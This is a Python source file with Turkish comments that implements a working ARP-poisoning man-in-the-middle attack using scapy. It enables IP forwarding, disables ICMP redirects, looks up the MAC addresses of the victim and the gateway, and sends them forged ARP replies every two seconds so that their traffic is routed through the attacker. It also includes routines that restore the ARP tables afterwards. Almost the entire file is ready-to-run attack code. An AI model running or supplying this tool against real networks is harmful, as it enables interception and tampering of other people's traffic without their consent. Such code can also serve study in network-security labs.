# arp_poison.py
from scapy.all import ARP, sendp, getmacbyip, Ether, srp1, conf
import threading
import time
import subprocess
import sys


class ARPPoison:
    def __init__(self, debug=False):
        self.stop_event = threading.Event()
        self.thread = None
        self.target_ip = None
        self.gateway_ip = None
        self.target_mac = None
        self.gateway_mac = None
        self.iface = None
        self.debug = debug

    def debug_print(self, msg):
        if self.debug:
            print(f"[DEBUG-ARP] {msg}")

    def enable_forwarding(self):
        try:
            subprocess.call(["sysctl", "-w", "net.ipv4.ip_forward=1"],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.call(["sysctl", "-w", "net.ipv4.conf.all.send_redirects=0"],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.call(["sysctl", "-w", f"net.ipv4.conf.{self.iface}.send_redirects=0"],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.call(["sysctl", "-w", "net.ipv4.conf.all.accept_redirects=0"],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            with open("/proc/sys/net/ipv4/ip_forward") as f:
                val = f.read().strip()

            if val == "1":
                print("[+] IP forwarding açıldı, ICMP redirect kapatıldı")
            else:
                print("[!] IP forwarding AÇILAMADI!")
        except Exception as e:
            print(f"[!] enable_forwarding hatası: {e}")

    def disable_forwarding(self):
        try:
            subprocess.call(["sysctl", "-w", "net.ipv4.ip_forward=0"],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.call(["sysctl", "-w", "net.ipv4.conf.all.send_redirects=1"],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            subprocess.call(["sysctl", "-w", "net.ipv4.conf.all.accept_redirects=1"],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            print("[+] IP forwarding kapatıldı, redirect ayarları geri alındı")
        except Exception as e:
            print(f"[!] disable_forwarding hatası: {e}")

    def set_static_arp(self):
        """141'in kendi ARP tablosuna statik kayıt ekle — forward sırasında ARP sorgusu atmasın"""
        try:
            subprocess.call(["arp", "-s", self.target_ip, self.target_mac])
            subprocess.call(["arp", "-s", self.gateway_ip, self.gateway_mac])
            print(f"[+] Statik ARP: {self.target_ip} → {self.target_mac}")
            print(f"[+] Statik ARP: {self.gateway_ip} → {self.gateway_mac}")
        except Exception as e:
            print(f"[!] Statik ARP eklenemedi: {e}")

    def remove_static_arp(self):
        try:
            subprocess.call(["arp", "-d", self.target_ip])
            subprocess.call(["arp", "-d", self.gateway_ip])
            print("[+] Statik ARP kayıtları temizlendi")
        except Exception as e:
            print(f"[!] Statik ARP temizlenemedi: {e}")

    def get_mac(self, ip, role):
        self.debug_print(f"{role} için MAC aranıyor: {ip}")

        # Yöntem 1: Scapy ARP sorgusu
        try:
            pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
            resp = srp1(pkt, iface=self.iface, timeout=2, verbose=False)
            if resp and resp.haslayer(ARP):
                mac = resp[ARP].hwsrc
                print(f"[+] {role} MAC: {mac}")
                return mac
        except Exception as e:
            self.debug_print(f"ARP sorgusu hatası: {e}")

        # Yöntem 2: getmacbyip
        mac = getmacbyip(ip)
        if mac:
            print(f"[+] {role} MAC: {mac}")
            return mac

        # Yöntem 3: Manuel giriş
        print(f"\n[!] {role} ({ip}) MAC adresi bulunamadı, manuel girin.")
        print(f"    Örnek: 08:00:27:63:b0:05")
        while True:
            mac = input(f"    {role} MAC: ").strip().lower()
            if len(mac) == 17 and mac.count(':') == 5:
                return mac
            print("[!] Geçersiz format!")

    def restore(self):
        if not self.target_mac or not self.gateway_mac:
            return
        print("[+] ARP tabloları onarılıyor...")

        # Hedefe: gateway'in gerçek MAC'ini söyle
        sendp(
            Ether(dst=self.target_mac) / ARP(
                op=2,
                pdst=self.target_ip, hwdst=self.target_mac,
                psrc=self.gateway_ip, hwsrc=self.gateway_mac
            ),
            iface=self.iface, count=5, verbose=False
        )

        # Gateway'e: hedefin gerçek MAC'ini söyle
        sendp(
            Ether(dst=self.gateway_mac) / ARP(
                op=2,
                pdst=self.gateway_ip, hwdst=self.gateway_mac,
                psrc=self.target_ip, hwsrc=self.target_mac
            ),
            iface=self.iface, count=5, verbose=False
        )
        print("[+] ARP tabloları onarıldı")

    def _poison_loop(self):
        print("\n" + "=" * 50)
        print("       ARP ZEHİRLEME AKTİF")
        print("=" * 50)
        print(f"[+] Hedef   : {self.target_ip} ({self.target_mac})")
        print(f"[+] Gateway : {self.gateway_ip} ({self.gateway_mac})")
        print(f"[+] İface   : {self.iface}")
        print("=" * 50)

        loop_count = 0
        while not self.stop_event.is_set():
            loop_count += 1
            self.debug_print(f"Zehirleme döngüsü #{loop_count}")

            # Hedefe: gateway benim diyoruz
            sendp(
                Ether(dst=self.target_mac) / ARP(
                    op=2,
                    psrc=self.gateway_ip, hwsrc=self.iface and conf.ifaces[self.iface].mac,
                    pdst=self.target_ip,  hwdst=self.target_mac
                ),
                iface=self.iface, verbose=False
            )

            # Gateway'e: hedef benim diyoruz
            sendp(
                Ether(dst=self.gateway_mac) / ARP(
                    op=2,
                    psrc=self.target_ip,  hwsrc=self.iface and conf.ifaces[self.iface].mac,
                    pdst=self.gateway_ip, hwdst=self.gateway_mac
                ),
                iface=self.iface, verbose=False
            )

            time.sleep(2)

    def start(self, target_ip, gateway_ip):
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip

        self.iface, _, _ = conf.route.route(target_ip)
        print(f"[+] Interface: {self.iface}")

        print("[+] MAC adresleri tespit ediliyor...")
        self.target_mac  = self.get_mac(target_ip,  "HEDEF")
        self.gateway_mac = self.get_mac(gateway_ip, "GATEWAY")

        if not self.target_mac or not self.gateway_mac:
            print("[!] MAC adresleri alınamadı!")
            return False

        self.set_static_arp()   # forward sırasında ARP sorgusu atmasın
        self.enable_forwarding()

        self.stop_event.clear()
        self.thread = threading.Thread(target=self._poison_loop, daemon=True)
        self.thread.start()
        return True

    def stop(self):
        print("\n[!] MITM durduruluyor...")
        self.stop_event.set()
        if self.thread and self.thread.is_alive():
            self.thread.join(timeout=3)
        self.restore()
        self.remove_static_arp()
        self.disable_forwarding()
        print("[+] MITM tamamen durduruldu")


if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Kullanım: sudo python3 arp_poison.py <HEDEF_IP> <GATEWAY_IP>")
        sys.exit(1)

    poisoner = ARPPoison(debug=True)
    try:
        if poisoner.start(sys.argv[1], sys.argv[2]):
            print("\n[!] MITM aktif. Durdurmak için CTRL+C...")
            while True:
                time.sleep(1)
    except KeyboardInterrupt:
        poisoner.stop()